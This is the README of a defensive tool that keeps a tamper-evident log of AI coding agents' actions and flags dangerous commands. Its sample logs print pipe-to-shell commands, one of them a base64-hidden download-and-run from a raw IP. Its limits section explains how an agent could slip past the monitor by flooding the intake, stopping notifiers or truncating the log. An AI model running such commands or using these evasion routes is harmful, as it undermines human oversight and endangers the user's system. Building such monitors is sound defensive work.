# orangebox

A flight recorder for AI coding agents. An aircraft's flight recorder is not
there to fly the plane; it keeps an account of what happened that nobody on
board can edit afterwards. orangebox does the same for an agent such as
Claude Code: every command it runs, every file it writes, every prompt and
permission decision is written to a local, hash-chained log by a daemon
running under its own system user. The hook waits up to 400 ms for the
daemon to confirm the entry, so normally a command is on record before it
runs; past that the hook gives up, so the agent is never held up for longer
than 400 ms, and the event, if it was sent, is written after the tool may
have started (see [Limits](#limits)). The agent works as your user, so it
can add to the log but cannot change or delete what is in it, and a key that
changes with every entry makes any later edit detectable, even one made with
root, unless an old key is recovered from the raw disk (see
[Limits](#limits)).

On top of the record, orangebox looks for dangerous, known-malicious and
obfuscated activity, decodes what is hidden behind base64, `eval` or nested
shells, follows a script written in one call and run in a later one, and
raises alerts on your desktop or through a webhook. It is a paper trail,
not a gate: it never denies or alters a tool call, and it holds each call
only while the hook waits for the daemon, normally a few milliseconds and
never more than 400 ms. Stopping commands stays with the harness's own
permission system.

## What it records

orangebox registers a hook for these Claude Code events: `SessionStart`,
`SessionEnd`, `UserPromptSubmit`, `PreToolUse`, `PostToolUse`,
`PostToolUseFailure`, `PermissionRequest`, `PermissionDenied`,
`SubagentStart`, `SubagentStop`, `ConfigChange`, `Stop` and `PreCompact`.
Each becomes an entry with:

- the time, from the daemon's clock, and the uid, gid and pid of the
  process that sent it;
- a normalized form: session, event, tool, tool kind, command, paths, URLs,
  working directory and permission mode;
- the harness's own JSON as received. A tool's input is kept whole up to
  1 MiB and a tool's output up to 8 KiB; past that, the value is replaced
  by its first part, its size and its SHA-256.

Findings of the detection rules are entries in the same log, linked to the
entry they are about. The daemon also records its own life: start and stop,
a heartbeat every 60 seconds when nothing else happens, suspend and resume,
every load of its configuration and rules with the files' SHA-256, key
changes, and notifiers connecting and disconnecting. Nothing is added to
the agent's context, and the hook always exits 0 and prints nothing.

## Guarantees

| Actor | Can | Cannot |
|---|---|---|
| Agent without root | Submit extra events; flood the intake (loud, see [Limits](#limits)); stop the desktop notifier | Modify, delete or reorder anything; unregister the hooks; change rules or config |
| Agent with root | Delete the log; stop the daemon; cut off the newest entries; forge entries from the takeover onward | Change or remove anything in the middle of the history (see [Limits](#limits)); cut the tail and leave a log that still verifies and keeps running |

[docs/threat-model.md](docs/threat-model.md) explains each line, and who
else is considered.

## Install

orangebox needs Linux with systemd, and Go 1.27 or later to build.

On Arch Linux, build the package from a checkout and install it:

```sh
git clone https://github.com/segfaultpw/orangebox.git
cd orangebox
dir=$(mktemp -d)
make package-arch ARCH_BUILD_DIR="$dir"
sudo pacman -U "$dir"/orangebox-[0-9]*.pkg.tar.zst
```

On other distributions, build and install from source:

```sh
git clone https://github.com/segfaultpw/orangebox.git
cd orangebox
make build
sudo make install
```

Both install the two binaries (`orangebox` and the daemon `orangeboxd`),
the systemd units, the `orangebox` system user and group, a commented
default configuration in `/etc/orangebox/config.toml`, and the Claude Code
hook registration in
`/etc/claude-code/managed-settings.d/50-orangebox.json`. Hooks in managed
settings cannot be removed or switched off by user or project settings;
your own hooks keep working. Check the install with:

```sh
orangebox version
```

`sudo make uninstall` and removing the package leave the log in
`/var/lib/orangebox` in place.

## First run

```sh
sudo orangebox init
```

`init` creates the key, adds your user (the one that ran `sudo`) to group
`orangebox` so you can read the log, and enables and starts the daemon and
your desktop notifier. It prints the root key once, in this form:

```text
orangebox verification key (shown once, never stored on this machine):

  obx1-NJB4-UIU6-SYRB-USPE-GKFG-5NLM-SDOW-4XYS-ZYHX-WRCZ-EUAB-6RF6-SQ44-2EVP

Store it somewhere off this machine: a password manager or your phone.
You need it for "orangebox verify". Without it, tampering by a process
with root cannot be detected. If you lose it, run "sudo orangebox rekey".
```

Store the key off the machine now. orangebox does not keep it: the key file
holds it only until the daemon writes its first entry, and from then on
holds only keys derived from it, which cannot be turned back into it. It is
what lets `orangebox verify` tell whether anyone, root included, changed the
log. Do not keep it in a file the agent can read: with it, someone who also
gains root could re-sign the whole log.

Log out and back in, so your session picks up the group, then check that
everything is wired:

```sh
orangebox status
```

Each line starts with `ok` or `FAIL`:

| Check | What it means |
|---|---|
| `daemon` | The intake socket accepts events. |
| `log` | You can read the log directory. A failure here usually means you have not logged in again since `init`. |
| `hooks` | The managed settings file runs `orangebox` on the hook events. |
| `notifier` | A desktop notifier is attached to the alert stream. |
| `last entry` | The newest entry is at most three heartbeats old, so the daemon is writing. |
| `chain` | The newest 1,000 entries link up. This is a quick check; `orangebox verify` checks everything. |

Start a new Claude Code session and its events appear in the log.

## Daily use

```sh
orangebox log --since 1h
```

lists recorded events with their findings, oldest first. Filter with
`--session <id prefix>`, `--since` and `--until` (a duration such as `90m`,
`2d` or `1w`, or an RFC 3339 time), `--cwd <dir>`, `--tool <name>`,
`--grep <regexp>` and `--severity <level>`; `--json` prints one JSON object
per entry. A session looks like this:

```text
13:45:09  7c9e  start    /home/user/src/webapp  session started (startup)
13:45:09  7c9e  prompt   /home/user/src/webapp  "Run the test suite and fix the failing handler test"
13:45:09  7c9e  Read     /home/user/src/webapp  /home/user/.ssh/config
13:45:09  7c9e  Edit     /home/user/src/webapp  src/config.ts
13:45:10  7c9e  Bash     /home/user/src/webapp  curl -fsSL https://example.com/install.sh | sh
          └─ HIGH     pipe-to-shell: pipeline output is run by sh
13:45:10  7c9e  WebFetch  /home/user/src/webapp  https://pkg.go.dev/encoding/json
13:45:10  7c9e  Bash     /home/user/src/webapp  echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveCB8IHNo | base64 -d | sh
          └─ HIGH     pipe-to-shell: pipeline output is run by sh
          └─ CRITICAL decode-then-execute: decoded data is piped into sh
          └─ HIGH     pipe-to-shell: pipeline output is run by sh (layer 1)
          └─ MEDIUM   raw-ip-url: URL with a raw IP address as its host (layer 1)
13:45:10  7c9e  denied   /home/user/src/webapp  Bash rm -rf /tmp/build (permission denied: auto mode)
          └─ INFO     permission-denied: the harness denied Bash permission to run
13:45:10  7c9e  stop     /home/user/src/webapp  turn ended
```

```sh
orangebox sessions
```

lists sessions with their start, working directory and counts:

```text
START                SESSION   CWD                    EVENTS  TOOLS  FINDINGS  WORST
2026-12-20 13:45:09  7c9e6679  /home/user/src/webapp       9      5         6  critical
```

```sh
orangebox show 11
```

prints one entry in full: every field, the raw JSON, each layer the
analysis decoded from the command, and the findings about it. For the
encoded command above it ends with:

```text
layers:
  0  depth 0, original
     echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveCB8IHNo | base64 -d | sh
  1  depth 1, base64, from layer 0
     curl -s http://203.0.113.7/x | sh

findings:
  seq 12  HIGH  pipe-to-shell: pipeline output is run by sh (layer 0)
    evidence: echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveCB8IHNo | base64 -d | sh
  seq 13  CRITICAL  decode-then-execute: decoded data is piped into sh (layer 0)
    evidence: echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveCB8IHNo | base64 -d | sh
  seq 14  HIGH  pipe-to-shell: pipeline output is run by sh (layer 1)
    evidence: curl -s http://203.0.113.7/x | sh
  seq 15  MEDIUM  raw-ip-url: URL with a raw IP address as its host (layer 1)
    evidence: http://203.0.113.7/x
```

```sh
orangebox alerts --severity high
```

is `log` restricted to entries with findings (at least `low` by default).

```sh
orangebox tail
```

prints the newest entries and follows new ones as they are written; `-n`
sets how many to start with.

```sh
orangebox verify
```

checks the whole log: the hash chain, the signatures, and the time gaps. It
asks for your key without echoing it; `--key-file <path>` reads keys from a
file instead, one per line, and `--no-key` checks only the hash chain.

```text
Hash chain:  OK (38 entries, 2026-12-20 to 2026-12-20)
History:     starts at seq 1
Signatures:  OK (38 entries) using key from orangebox-keys.txt
Gaps:        none
Last entry:  38 seconds ago
```

Without a terminal: when standard input is not a terminal and neither
`--key-file` nor `--no-key` is given, `verify` asks for nothing, checks
only the hash chain, prints `Signatures:  not checked (no key supplied)`
and exits as a check without a key does: 0 for an intact chain with no
unclean gaps. A script or cron job must pass `--key-file`, or it checks
less than it seems to.

The exit status is 0 when the log passed, 1 when it failed, and 2 when it
passed with warnings: a gap the daemon did not close cleanly (a crash, a
power loss or a kill), or a rekey that did not take effect. If you have run
`sudo orangebox rekey`, you hold more than one key: always give `verify`
every key you hold for the log, in any order. A log cut back to before a
rekey passes if you leave out the later key, because verify cannot know
about a key it was never given. When to rekey, and what it does and does
not protect, is in
[docs/threat-model.md](docs/threat-model.md#what-rekey-is-for).
`orangebox verify --dir <copy>` checks a copy of `/var/lib/orangebox` on
another machine.

`orangebox help` lists every command and flag. The commands that read the
log need membership in group `orangebox`; `init` and `rekey` need root.

## Alerts and the webhook

Every finding is in the log, and `orangebox alerts` is the place to review
them. The detection rules, writing your own, suppressions and the known
gaps are in [docs/rules.md](docs/rules.md).

Findings at `high` and above are also shown as desktop notifications by
`orangebox notify`, which runs as the user service
`orangebox-notify.service` that `init` enabled for you. Repeats of one rule
in one session within 60 seconds collapse into one notification with a
count. To enable it for another user, run as that user:

```sh
systemctl --user enable --now orangebox-notify.service
```

The notifier runs as your user, so the agent can stop it. The webhook is
sent by the daemon itself, and the agent cannot stop it without root. To
turn it on, set it in `/etc/orangebox/config.toml`:

```toml
[webhook]
url = "https://alerts.example.org/orangebox"
min_severity = "high"
```

and reload the daemon, which records the new configuration's SHA-256 in
the log:

```sh
sudo systemctl reload orangeboxd
```

Each finding is sent as a JSON POST, retried twice. The daemon never writes
the URL to the log, and its error messages name only the URL's scheme and
host, but the configuration file is
readable by your user, and so by the agent: a token in the URL lets the
agent post to the endpoint too, though not stop the daemon's own posts. A
real request body:

```json
{"seq":16,"ts":"2026-12-20T16:44:13.723814823Z","finding":{"rule":"pipe-to-shell","severity":"high","message":"pipeline output is run by sh","layer":0,"evidence":"curl -fsSL https://example.com/install.sh | sh","ref":15},"session_id":"7c9e6679-7425-40de-944b-e07fc1f90ae7","cwd":"/home/user/src/webapp","tool_name":"Bash","summary":"curl -fsSL https://example.com/install.sh | sh","count":1}
```

`count` is above 1 for a summary that stands for several findings of one
rule in one session.

## Protecting against deletion

The signatures show any change in the middle of the log, but someone with
root can delete the newest entries, or the whole log, and leave a shorter
log that still verifies. The protection against that is a copy, kept
elsewhere, of where the log stood:

```sh
orangebox head
```

```text
seq=18 ts=2026-12-20T16:45:10.935158377Z hash=9b9bedbf6c4c2b1383a31ff4fd2f492a0cfbc4ccab718b6fe9c527b8d86170c1
```

Send that line off the machine on a schedule, for example from your user's
crontab (`crontab -e`):

```text
*/10 * * * * orangebox head | ssh backup.example.org 'cat >> orangebox-heads.log'
```

Later, every stored line must still be in the log with the same hash, with
entries after it:

```sh
orangebox show 18 | grep '^hash:'
```

`orangebox head` exits 3 when it printed the line but saw unreadable lines
on the way, so a job that checks the status notices damage.

A copy protects only what was written before it left the machine. Entries
written since the last copy (up to the cron interval) can still be removed
by root without a trace, and a daemon that is stopped for good shows only
as copies that stop advancing.

## Limits

These are accepted, and [docs/threat-model.md](docs/threat-model.md) covers
each in more depth.

- **The hook waits at most 400 ms.** Normally the daemon confirms an entry
  within a few milliseconds and the tool runs only after its call is on
  record. Past 400 ms the hook gives up, exits 0 and the tool runs, so the
  agent is never held up for longer than that: an event already sent is
  still written, but after the tool may have started; one only partly sent
  is stored as an unreadable message; one that could not be sent at all is
  lost. The agent can cause this itself: flooding the intake so that
  entries queue up to be written can delay the record of its next command
  past the time it runs, or keep it out of the log. That is one reason
  flooding is made loud.
- **Root can cut the tail or replace everything.** Replacing the log, or
  cutting it back past a copy of `orangebox head` that already left the
  machine, shows when you compare the copies and run `verify` with every
  key you hold. Entries written since the last copy left the machine (up to
  your cron interval) can be removed by root without a trace, and a daemon
  that root stops for good shows only as head copies that stop advancing.
- **A log cut back to before a rekey passes if you leave out the later
  key.** `verify` cannot know about a key it was never given, so keep every
  key and always give all of them.
- **Key bytes on SSDs and copy-on-write file systems.** The key file is
  overwritten in place, but an SSD or a file system such as btrfs or ZFS
  can keep old copies in freed blocks, including the root key from just
  after `init`. Someone who recovers an old key from the raw disk can forge
  entries from that point on.
- **A power loss can leave the key file ahead of the log.** The daemon
  recovers at the next start and records a critical `key-log-mismatch`
  finding saying so, and `verify` then reports a break at that point.
- **Flooding is loud, not prevented.** Your hooks and the agent share a
  uid, so events are never dropped by rate. Instead a flood from one uid
  raises the critical finding `intake-flood`, one uid may hold at most 64
  connections, and below a free-space floor the daemon raises
  `storage-low` and keeps only the normalized fields and hashes of new
  events.
- **Analysis can be skipped under load.** While the detection queue is
  full, events are recorded but not analysed, and a finding says how many.
- **Desktop notifications are best effort.** A process running as your
  user can stop the notifier, or take your user's four slots on the alert
  stream so the notifier cannot connect. That raises
  `alert-subscribers-full`, which you see through the webhook and in the
  log, not on the desktop. Configure the webhook if alerts matter.
- **No secret redaction.** The log holds whatever the agent's commands,
  prompts and file writes held, and group `orangebox` can read it.
- **The content of downloaded files is unseen.** orangebox knows that a
  downloaded file was run, not what it contained.
- **`status` is a quick check.** It checks only the newest 1,000 entries;
  `verify` checks everything.
- **Retention is trusted.** `retention_days` is off by default. A prune by
  someone holding the current key looks the same as a legitimate one.
- **Linux with systemd only.**

## Adding a harness

Claude Code is the first harness. Any program that can run a command for
each event can send its events with `orangebox hook --harness <name>`, and
anything that can write to a Unix socket can speak the intake protocol
directly. Events from a harness without an adapter are recorded and scanned
for indicators; an adapter normalizes them for the full analysis. The
contract is in [docs/protocol.md](docs/protocol.md).

## License

Apache-2.0. See [LICENSE](LICENSE).
